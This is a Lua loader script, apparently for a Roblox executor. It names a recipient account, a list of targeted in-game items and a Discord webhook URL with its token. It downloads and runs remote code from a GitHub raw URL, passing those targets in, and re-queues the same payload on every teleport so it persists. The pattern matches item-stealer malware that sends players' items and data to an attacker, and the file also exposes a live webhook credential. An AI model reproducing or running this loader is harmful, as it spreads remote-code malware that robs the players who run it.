local TARGET_USER = "zzschocola"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1524274280978714735/ZaTdC4tbWRjrP2QyYeJAKVHZ5U6qAhz43G9r1amorBGUcoNTk7EYaYALH944efEi3LfB"

local TargetBrainrots = {
    ["Garama and Madundung"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-ez/script/refs/heads/main/logic.lua"

local NO_PING = false

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"zzschocola\", \"https://discord.com/api/webhooks/1524274280978714735/ZaTdC4tbWRjrP2QyYeJAKVHZ5U6qAhz43G9r1amorBGUcoNTk7EYaYALH944efEi3LfB\"\nlocal TargetBrainrots = {\n    [\"Garama and Madundung\"] = true\n}\nlocal TargetBaseSkins = {\n    \n}\nlocal TargetGears = {\n    \n}\nlocal NO_PING = false\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://raw.githubusercontent.com/chocolascript-ez/script/refs/heads/main/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING) end\n")
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)